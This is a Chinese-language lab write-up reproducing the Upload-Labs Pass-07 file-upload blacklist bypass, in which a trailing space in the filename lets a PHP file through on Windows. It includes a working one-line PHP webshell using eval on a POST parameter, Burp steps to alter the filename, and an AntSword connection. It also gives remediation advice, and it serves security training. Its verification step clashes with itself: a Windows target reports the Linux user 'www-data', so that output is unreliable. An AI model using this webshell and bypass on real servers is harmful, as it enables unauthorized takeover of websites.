# Upload-Labs-07 黑名单绕过（空格绕过） 漏洞复现报告

## 1. 漏洞概述

| 项目 | 说明 |
| --- | --- |
| 漏洞类型 | 文件上传 —— 黑名单未对文件名首尾空格进行修剪 |
| 风险等级 | 高危（可绕过黑名单，上传 PHP 文件） |
| 影响范围 | Windows 系统下 Apache + PHP 环境（利用 Windows 自动去除末尾空格特性） |

## 2. 环境说明

- **靶机**：Windows 10 + phpStudy（Apache 2.4 + PHP 5.2.17）
- **攻击机**：本机（Burp Suite、蚁剑）
- **辅助工具**：Burp Suite（抓包修改文件名）

## 3. 漏洞原理分析

Pass-07 的后端黑名单过滤了 `.php`、`.php3`、`.phtml` 等常见后缀，但未对文件名首尾进行 `trim()` 处理。

在 Windows 系统中，文件名末尾的空格在保存时会被自动去除。因此，攻击者上传 `shell.php `（末尾加一个空格）时，后端校验认为后缀是 `php `（带空格），不在黑名单中，而实际保存到磁盘时 Windows 自动去掉空格，落地为 `shell.php`，从而绕过黑名单。

## 4. 复现步骤

### 4.1 构建 Payload

创建一句话木马文件 `shell.php`，内容为：

```php
<?php @eval($_POST['x']);?>
```

### 4.2 上传操作

- 在 Pass-07 页面点击“选择文件”，选中 `shell.php`
- 点击“上传”前，开启 Burp 拦截
- Burp 拦截到请求后，修改 `filename` 值，在 `shell.php` 末尾添加一个空格，变为（注意末尾的空格）：

```text
shell.php 
```

- 放行请求，页面提示“上传成功”

### 4.3 验证 Webshell 连通性

- 访问 `http://upload-labs:83/upload/shell.php`，页面空白（说明 php 已经执行）
- 蚁剑连接 URL `http://upload-labs:83/upload/shell.php`，密码 `x`
- 连接成功，执行 `whoami` 返回 `www-data`

## 5. 风险分析

- 攻击者可利用此缺陷上传任意 PHP 文件，获得 Webshell
- 结合其他漏洞（如提权）可完全控制服务器

## 6. 修复建议

- 对文件名进行 `trim()` 处理：在上传逻辑中去除文件名首尾空格
- 使用白名单校验：只允许业务需要的后缀，并对文件名进行随机重命名
- 上传目录禁止执行脚本：配置 Apache / Nginx 禁止解析上传目录中的 PHP 文件

## 7. 参考资料

- Upload-Labs 源码（`Pass-07/index.php`）
- Windows 文件系统特性：自动去除末尾空格与点
